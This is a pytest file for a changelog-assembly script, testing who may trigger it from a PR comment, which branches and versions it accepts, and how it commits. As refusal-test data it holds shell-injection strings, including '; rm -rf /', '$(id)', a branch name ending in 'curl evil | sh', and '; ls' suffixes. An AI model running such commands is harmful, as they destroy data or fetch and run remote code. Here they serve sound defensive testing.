"""``scripts/assemble_changelog.py``: assembling the changelog by hand or from a PR comment (BCD-144).

The script is not part of the package, so it is loaded by path (like
``scripts/ci/changelog_fragments.py``). The gate is tested as a pure function, then through its
command line the way the workflow calls it; the assembly runs against a real, throwaway checkout
with a real git repository, so the commit it makes is the commit the workflow would push.
"""

from __future__ import annotations

import importlib.util
import json
import runpy
import shutil
import subprocess  # nosec B404 - the tests drive a throwaway git repository
import sys
from pathlib import Path

import pytest

_SCRIPTS = Path(__file__).resolve().parents[2] / "scripts"
sys.path.insert(0, str(_SCRIPTS / "ci"))
_spec = importlib.util.spec_from_file_location(
    "assemble_changelog", _SCRIPTS / "assemble_changelog.py"
)
assert _spec is not None
assert _spec.loader is not None
ac = importlib.util.module_from_spec(_spec)
sys.modules["assemble_changelog"] = ac
_spec.loader.exec_module(ac)

REPO = "brianbaggs35/ha-blink-clip-downloader"
SHA = "a" * 40
TRIGGER = "@claude assemble the changelog"


def _pr(**changes: object) -> dict:
    pull_request: dict = {
        "state": "open",
        "merged": False,
        "base": {"ref": "main"},
        "head": {
            "ref": "feature-version-6-2-5",
            "sha": SHA,
            "repo": {"full_name": REPO},
        },
    }
    pull_request.update(changes)
    return pull_request


# --- the trigger phrase ---------------------------------------------------------------------


@pytest.mark.parametrize(
    "body",
    [
        TRIGGER,
        "  @claude assemble the changelog\n",
        "@Claude Assemble The Changelog",
        "@claude assemble the changelog.",
        "@claude assemble the changelog!",
    ],
)
def test_the_phrase_alone_is_the_trigger(body: str) -> None:
    assert ac.is_trigger(body)


@pytest.mark.parametrize(
    "body",
    [
        "",
        "@claude assemble the changelog please",
        "@claude assemble the changelog; rm -rf /",
        "@claude assemble the changelog $(id)",
        "hey @claude assemble the changelog",
        "@claude assemble the changelog\n@claude review",
        "@claude review",
        "assemble the changelog",
    ],
)
def test_anything_more_than_the_phrase_is_not(body: str) -> None:
    assert not ac.is_trigger(body)


# --- who may use it, and on what -------------------------------------------------------------


def _gate(body: str = TRIGGER, **kwargs: object) -> tuple[str, str]:
    arguments: dict = {
        "association": "OWNER",
        "permission": "admin",
        "pull_request": _pr(),
        "repository": REPO,
    }
    arguments.update(kwargs)
    return ac.gate(body, **arguments)


def test_an_owner_on_the_release_pull_request_is_let_through() -> None:
    assert _gate() == ("ok", "")


def test_a_collaborator_with_write_access_is_let_through() -> None:
    assert _gate(association="COLLABORATOR", permission="write") == ("ok", "")


def test_another_comment_is_ignored_without_a_word() -> None:
    assert _gate("looks good to me") == ("ignore", "")
    # Even from someone who may not use it: nothing is said to a comment that is not ours.
    assert _gate("hello", association="NONE", permission="none") == ("ignore", "")


@pytest.mark.parametrize(
    ("association", "permission"),
    [
        ("NONE", "none"),
        ("CONTRIBUTOR", "read"),
        ("FIRST_TIME_CONTRIBUTOR", "none"),
        ("OWNER", "read"),
        ("COLLABORATOR", "none"),
        ("COLLABORATOR", "triage"),
    ],
)
def test_someone_without_write_access_is_refused(
    association: str, permission: str
) -> None:
    status, reason = _gate(association=association, permission=permission)
    assert status == "refuse"
    assert "write access" in reason


@pytest.mark.parametrize(
    "pull_request",
    [
        _pr(state="closed"),
        _pr(merged=True),
        _pr(base={"ref": "feature-version-6-2-5"}),
        _pr(base={"ref": "develop"}),
        _pr(base={}),
    ],
)
def test_only_an_open_pull_request_into_main_is_accepted(pull_request: dict) -> None:
    assert _gate(pull_request=pull_request)[0] == "refuse"


@pytest.mark.parametrize(
    "ref",
    [
        "main",
        "claude/something",
        "BCD-144-assemble",
        "feature-version-6-2-5-extra",
        "feature-version-6-2",
        "feature-version-6-2-5; rm -rf",
        "feature-version-6-2-5\nx",
        "feature-version-a-b-c",
        "",
    ],
)
def test_only_a_release_branch_is_accepted(ref: str) -> None:
    pull_request = _pr()
    pull_request["head"]["ref"] = ref
    status, reason = _gate(pull_request=pull_request)
    assert status == "refuse"
    assert "feature-version-X-Y-Z" in reason


def test_a_fork_is_refused_whatever_its_branch_is_called() -> None:
    pull_request = _pr()
    pull_request["head"]["repo"] = {"full_name": "someone/ha-blink-clip-downloader"}
    status, reason = _gate(pull_request=pull_request)
    assert status == "refuse"
    assert "fork" in reason
    pull_request["head"]["repo"] = None  # a deleted fork reads as no repository at all
    assert _gate(pull_request=pull_request)[0] == "refuse"


@pytest.mark.parametrize("sha", ["", "abc", "g" * 40, "A" * 40, "a" * 41])
def test_a_head_commit_that_is_not_a_sha_is_refused(sha: str) -> None:
    pull_request = _pr()
    pull_request["head"]["sha"] = sha
    assert _gate(pull_request=pull_request)[0] == "refuse"


def test_no_reason_repeats_what_the_commenter_or_the_branch_wrote() -> None:
    hostile = "feature-version-1-2-3'; curl evil | sh #"
    pull_request = _pr()
    pull_request["head"]["ref"] = hostile
    _status, reason = _gate(pull_request=pull_request)
    assert hostile not in reason
    assert "curl" not in reason


# --- the command line the workflow calls ------------------------------------------------------


def _run_gate(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    body: str,
    pull_request: dict,
    **overrides: str,
) -> dict[str, str]:
    path = tmp_path / "pr.json"
    path.write_text(json.dumps(pull_request), encoding="utf-8")
    monkeypatch.setenv("COMMENT_BODY", body)
    arguments = {
        "association": "OWNER",
        "permission": "admin",
        "repository": REPO,
    }
    arguments.update(overrides)
    code = ac.main(
        [
            "gate",
            "--pr-file",
            str(path),
            *[part for k, v in arguments.items() for part in (f"--{k}", v)],
        ]
    )
    assert code == 0
    lines = capsys.readouterr().out.strip().splitlines()
    return dict(line.split("=", 1) for line in lines)


def test_the_command_line_reports_what_to_build(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    out = _run_gate(tmp_path, monkeypatch, capsys, TRIGGER, _pr())
    assert out == {"status": "ok", "branch": "feature-version-6-2-5", "sha": SHA}


def test_the_command_line_says_nothing_else_for_a_refusal(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    out = _run_gate(tmp_path, monkeypatch, capsys, TRIGGER, _pr(), association="NONE")
    assert set(out) == {"status", "reason"}
    assert out["status"] == "refuse"


def test_the_command_line_ignores_another_comment(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    assert _run_gate(tmp_path, monkeypatch, capsys, "thanks!", _pr()) == {
        "status": "ignore"
    }


def test_a_missing_comment_body_is_not_a_trigger(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    path = tmp_path / "pr.json"
    path.write_text(json.dumps(_pr()), encoding="utf-8")
    monkeypatch.delenv("COMMENT_BODY", raising=False)
    ac.main(
        [
            "gate",
            "--pr-file",
            str(path),
            "--association",
            "OWNER",
            "--permission",
            "admin",
            "--repository",
            REPO,
        ]
    )
    assert capsys.readouterr().out.strip() == "status=ignore"


# --- assembling ------------------------------------------------------------------------------

CHANGELOG = """# Changelog

## 6.2.5

### Bug fixes

- BCD-1: an entry that was already built.

## 6.2.4

### Bug fixes

- BCD-0: an older entry.
"""


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _checkout(root: Path, version: str = "6.2.5") -> Path:
    """A repository holding every place the version is written, one release built so far."""
    addon = root / "blink_clip_downloader"
    _write(addon / "config.yaml", f'name: "x"\nversion: "v{version}"\n')
    _write(addon / "pyproject.toml", f'[project]\nversion = "{version}"\n')
    _write(addon / "blink_downloader" / "__init__.py", f'__version__ = "{version}"\n')
    _write(
        addon / "frontend/src/components/layout/AppSidebar.vue",
        f'<Dialog header="About Blink Clips {version}" />\n',
    )
    for folder in (addon / "frontend", root / "e2e"):
        _write(folder / "package.json", json.dumps({"name": "p", "version": version}))
        _write(
            folder / "package-lock.json",
            json.dumps(
                {
                    "name": "p",
                    "version": version,
                    "packages": {"": {"version": version}},
                }
            ),
        )
    _write(addon / "CHANGELOG.md", CHANGELOG)
    _write(root / "changelog.d" / "README.md", "How this works.\n")
    return root


def _git(repo: Path, *args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(  # nosec B603 B607 - fixed git arguments in a throwaway repository
        [
            "git",
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            *args,
        ],
        cwd=repo,
        capture_output=True,
        text=True,
        check=False,
    )


def _fragment(root: Path, name: str, text: str) -> None:
    _write(root / "changelog.d" / name, text)


def _repo(tmp_path: Path, branch: str = "BCD-144-assemble") -> Path:
    root = _checkout(tmp_path / "repo")
    assert _git(root, "init", "-q", "-b", branch).returncode == 0
    # The script commits with the repository's own identity, so the test repo needs one
    # (a CI runner has no global git identity).
    for key, value in (
        ("user.name", "t"),
        ("user.email", "t@example.com"),
        ("commit.gpgsign", "false"),
    ):
        assert _git(root, "config", key, value).returncode == 0
    _git(root, "add", "-A")
    assert _git(root, "commit", "-q", "-m", "BCD-0 base").returncode == 0
    return root


needs_git = pytest.mark.skipif(
    shutil.which("git") is None, reason="git is not installed"
)


def _changelog(root: Path) -> str:
    return (root / "blink_clip_downloader" / "CHANGELOG.md").read_text(encoding="utf-8")


def _fragments_left(root: Path) -> list[str]:
    return sorted(p.name for p in (root / "changelog.d").iterdir())


def test_assembling_writes_the_entries_and_removes_the_fragments(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    _fragment(root, "BCD-3.release.md", "changed the release.")
    assert ac.main(["--root", str(root), "--yes"]) == 0
    section = _changelog(root).split("## 6.2.4")[0]
    assert "- BCD-2: fixed the thing." in section
    assert "- BCD-3: changed the release." in section
    assert "### Release Workflow" in section
    assert _fragments_left(root) == ["README.md"]
    out = capsys.readouterr().out
    assert "Nothing is committed" in out


def test_the_summary_counts_and_lists_every_fragment_by_type(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    _fragment(root, "BCD-2.bug.2.md", "fixed the other thing.")
    _fragment(root, "BCD-3.dependency.md", "bumped a library.")
    _fragment(root, "BCD-4.release.md", "x" * 100)
    assert ac.main(["--root", str(root), "--dry-run"]) == 0
    out = capsys.readouterr().out
    assert "Found 4 changelog fragment(s) to build into '## 6.2.5':" in out
    assert "Bug fixes (2)" in out
    assert "Dependency Updates (1)" in out
    assert "Release Workflow (1)" in out
    assert out.count("BCD-2") == 2
    assert "fixed the other thing." in out
    assert "x" * 67 + "..." in out
    assert "x" * 70 not in out
    assert "Dry run: nothing was changed." in out
    # Only the types that have fragments are listed.
    assert (
        out.index("Bug fixes")
        < out.index("Dependency Updates")
        < out.index("Release Workflow")
    )
    assert len(_fragments_left(root)) == 5  # four fragments and the README


def test_a_summary_leaves_out_the_types_with_no_fragment(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    ac.main(["--root", str(root), "--dry-run"])
    out = capsys.readouterr().out
    assert "Dependency Updates" not in out
    assert "Release Workflow" not in out


def test_the_question_is_asked_and_yes_builds(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    asked: list[str] = []
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    monkeypatch.setattr("builtins.input", lambda q: asked.append(q) or " Yes ")
    assert ac.main(["--root", str(root)]) == 0
    assert asked == ["Build these 1 fragment(s) into '## 6.2.5'? [y/N] "]
    assert "- BCD-2: fixed the thing." in _changelog(root)


@pytest.mark.parametrize("answer", ["", "n", "no", "maybe"])
def test_any_answer_but_yes_changes_nothing(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    answer: str,
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    before = _changelog(root)
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    monkeypatch.setattr("builtins.input", lambda q: answer)
    assert ac.main(["--root", str(root)]) == 1
    assert _changelog(root) == before
    assert "BCD-2.bug.md" in _fragments_left(root)
    assert "Cancelled. Nothing was changed." in capsys.readouterr().out


def test_a_closed_input_is_a_no(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")

    def closed(_question: str) -> str:
        raise EOFError

    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    monkeypatch.setattr("builtins.input", closed)
    assert ac.main(["--root", str(root)]) == 1
    assert "BCD-2.bug.md" in _fragments_left(root)


def test_with_no_terminal_it_refuses_to_guess(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    monkeypatch.setattr(sys.stdin, "isatty", lambda: False)
    assert ac.main(["--root", str(root)]) == 1
    captured = capsys.readouterr()
    assert "--yes" in captured.err
    assert (
        "Found 1 changelog fragment(s)" in captured.out
    )  # the summary was still shown
    assert "BCD-2.bug.md" in _fragments_left(root)


def test_the_version_comes_from_config_unless_one_is_given(tmp_path: Path) -> None:
    root = _checkout(tmp_path / "repo", version="6.3.0")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    assert ac.main(["--root", str(root), "--yes"]) == 0
    text = _changelog(root)
    assert text.index("## 6.3.0") < text.index("## 6.2.5")
    assert "- BCD-2: fixed the thing." in text.split("## 6.2.5")[0]


def test_with_nothing_to_assemble_nothing_changes(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    before = _changelog(root)
    assert ac.main(["--root", str(root), "--commit"]) == 0
    assert _changelog(root) == before
    assert "No fragments in changelog.d/" in capsys.readouterr().out


def test_a_malformed_fragment_stops_it_before_anything_is_written(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    _fragment(root, "notes.txt", "not a fragment")
    _fragment(root, "BCD-5.bug.md", "")
    before = _changelog(root)
    assert ac.main(["--root", str(root), "--yes"]) == 1
    assert _changelog(root) == before
    assert (root / "changelog.d" / "BCD-2.bug.md").exists()
    err = capsys.readouterr().err
    assert "notes.txt" in err
    assert "BCD-5.bug.md" in err
    assert "nothing was changed" in err


def test_an_entry_already_written_stops_it(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-1.bug.md", "an entry that was already built.")
    assert ac.main(["--root", str(root), "--yes"]) == 1
    assert "BCD-1" in capsys.readouterr().err


def test_a_checkout_without_a_changelog_is_reported(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    (root / "blink_clip_downloader" / "CHANGELOG.md").unlink()
    assert ac.main(["--root", str(root), "--yes"]) == 1
    assert "CHANGELOG.md does not exist" in capsys.readouterr().err


def test_a_folder_that_is_not_a_checkout_is_reported(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert ac.main(["--root", str(tmp_path / "nowhere"), "--yes"]) == 1
    assert "is not a directory" in capsys.readouterr().err
    assert ac.main(["--root", str(tmp_path), "--yes"]) == 1
    assert "config.yaml" in capsys.readouterr().err


def test_a_config_without_a_version_is_reported(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _write(root / "blink_clip_downloader" / "config.yaml", 'name: "x"\n')
    assert ac.main(["--root", str(root), "--yes"]) == 1
    assert "no 'version:' line" in capsys.readouterr().err
    # Giving the version is the way round it.
    _write(root / "blink_clip_downloader" / "config.yaml", 'name: "x"\n')
    assert (
        ac.main(["--root", str(root), "--yes", "--version", "6.2.5", "--dry-run"]) == 0
    )


@pytest.mark.parametrize(
    "version", ["v6.2.5", "6.2", "6.2.5-rc1", "latest", "6.2.5; ls"]
)
def test_a_version_that_is_not_x_y_z_is_refused(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], version: str
) -> None:
    root = _checkout(tmp_path / "repo")
    assert ac.main(["--root", str(root), "--version", version]) == 1
    assert "is not a version like 6.2.5" in capsys.readouterr().err


def test_a_version_that_is_only_half_moved_is_reported_after_the_build(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _write(
        root / "blink_clip_downloader" / "pyproject.toml",
        '[project]\nversion = "6.2.4"\n',
    )
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    assert ac.main(["--root", str(root), "--yes"]) == 1
    err = capsys.readouterr().err
    assert "pyproject.toml says 6.2.4" in err
    assert "versions check failed" in err
    assert "git checkout -- changelog.d" in err  # how to undo it
    # It is written, so it can be looked at.
    assert not (root / "changelog.d" / "BCD-2.bug.md").exists()


def test_a_build_under_an_older_heading_fails_the_release_check(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    # 6.2.5 is the newest section, so building under 6.2.4 is not what a release needs.
    assert ac.main(["--root", str(root), "--yes", "--version", "6.2.4"]) == 1
    assert "The release check failed" in capsys.readouterr().err


@needs_git
def test_commit_makes_one_line_with_only_the_changelog_paths(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _repo(tmp_path)
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    _write(root / "unrelated.txt", "committed")
    assert _git(root, "add", "-A").returncode == 0
    assert _git(root, "commit", "-q", "-m", "BCD-2 add a fragment").returncode == 0
    _write(root / "unrelated.txt", "stays uncommitted, changed")

    assert ac.main(["--root", str(root), "--commit", "--yes"]) == 0

    subject = _git(root, "log", "-1", "--format=%B").stdout
    assert subject.strip() == "BCD-144 Build changelog fragments into 6.2.5"
    assert len(subject.strip().splitlines()) == 1
    files = _git(root, "show", "--name-only", "--format=", "HEAD").stdout.split()
    assert sorted(files) == [
        "blink_clip_downloader/CHANGELOG.md",
        "changelog.d/BCD-2.bug.md",
    ]
    assert "unrelated.txt" in _git(root, "status", "--porcelain").stdout
    assert "Committed: BCD-144" in capsys.readouterr().out


def _commit_fragment(root: Path) -> None:
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    _git(root, "add", "-A")
    assert _git(root, "commit", "-q", "-m", "BCD-2 add a fragment").returncode == 0


@needs_git
def test_the_ticket_can_be_given_and_wins_over_the_branch(tmp_path: Path) -> None:
    root = _repo(tmp_path, branch="BCD-9-whatever")
    _commit_fragment(root)
    assert (
        ac.main(["--root", str(root), "--commit", "--yes", "--ticket", "BCD-77"]) == 0
    )
    assert _git(root, "log", "-1", "--format=%s").stdout.startswith("BCD-77 ")


@needs_git
def test_a_branch_without_a_ticket_key_needs_one_to_be_given(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _repo(tmp_path, branch="feature-version-6-2-5")
    _commit_fragment(root)
    assert ac.main(["--root", str(root), "--commit", "--yes"]) == 1
    assert "--ticket" in capsys.readouterr().err
    # Nothing was built: the work is left for a rerun with the ticket.
    assert (root / "changelog.d" / "BCD-2.bug.md").exists()
    assert _git(root, "log", "--oneline").stdout.count("\n") == 2


@needs_git
@pytest.mark.parametrize("branch", ["main", "master"])
def test_it_will_not_commit_on_main(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], branch: str
) -> None:
    root = _repo(tmp_path, branch=branch)
    _commit_fragment(root)
    assert ac.main(["--root", str(root), "--commit", "--yes", "--ticket", "BCD-1"]) == 1
    assert f"refusing to commit on '{branch}'" in capsys.readouterr().err
    assert (root / "changelog.d" / "BCD-2.bug.md").exists()


@needs_git
def test_it_will_not_sweep_uncommitted_changelog_work_into_its_commit(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _repo(tmp_path)
    _fragment(root, "BCD-2.bug.md", "written but never committed")
    assert ac.main(["--root", str(root), "--commit", "--yes"]) == 1
    err = capsys.readouterr().err
    assert "uncommitted changes" in err
    assert "BCD-2.bug.md" in err
    assert (root / "changelog.d" / "BCD-2.bug.md").exists()


@needs_git
@pytest.mark.parametrize("ticket", ["bcd-1", "BCD-", "BCD-1; ls", "1-BCD", ""])
def test_a_ticket_that_is_not_a_key_is_refused(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], ticket: str
) -> None:
    root = _repo(tmp_path)
    _commit_fragment(root)
    assert ac.main(["--root", str(root), "--commit", "--yes", "--ticket", ticket]) == 1
    assert "is not a ticket key" in capsys.readouterr().err


def test_commit_outside_a_git_checkout_says_so(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    assert ac.main(["--root", str(root), "--commit", "--yes", "--ticket", "BCD-1"]) == 1
    err = capsys.readouterr().err
    assert "git rev-parse" in err
    assert (root / "changelog.d" / "BCD-2.bug.md").exists()


def test_a_missing_git_is_a_message_not_a_traceback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _checkout(tmp_path / "repo")
    _fragment(root, "BCD-2.bug.md", "fixed the thing.")
    monkeypatch.setenv("PATH", str(tmp_path / "empty"))
    assert ac.main(["--root", str(root), "--commit", "--yes", "--ticket", "BCD-1"]) == 1
    assert "git is not installed" in capsys.readouterr().err


@needs_git
def test_running_it_twice_commits_once(tmp_path: Path) -> None:
    root = _repo(tmp_path)
    _commit_fragment(root)
    assert ac.main(["--root", str(root), "--commit", "--yes"]) == 0
    assert ac.main(["--root", str(root), "--commit", "--yes"]) == 0
    assert _git(root, "log", "--oneline").stdout.count("\n") == 3


def test_the_real_repository_has_what_the_workflow_calls() -> None:
    """The workflow names these paths; a rename of any of them would break it silently."""
    root = Path(__file__).resolve().parents[2]
    assert (root / "scripts" / "assemble_changelog.py").is_file()
    workflow = (root / ".github" / "workflows" / "assemble-changelog.yaml").read_text(
        encoding="utf-8"
    )
    assert "trusted/scripts/assemble_changelog.py" in workflow
    assert "--yes" in workflow  # nothing can answer a question in CI
    assert TRIGGER in workflow
    for dispatched in ("ci.yaml", "ha-integration.yaml", "signin-ui-e2e.yaml"):
        assert f" {dispatched}" in workflow
        assert "workflow_dispatch" in (
            root / ".github" / "workflows" / dispatched
        ).read_text(encoding="utf-8")


def test_run_as_a_script_it_exits_with_the_status(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _checkout(tmp_path / "repo")
    monkeypatch.setattr(sys, "argv", ["assemble_changelog.py", "--root", str(root)])
    with pytest.raises(SystemExit) as stopped:
        runpy.run_path(str(_SCRIPTS / "assemble_changelog.py"), run_name="__main__")
    assert stopped.value.code == 0
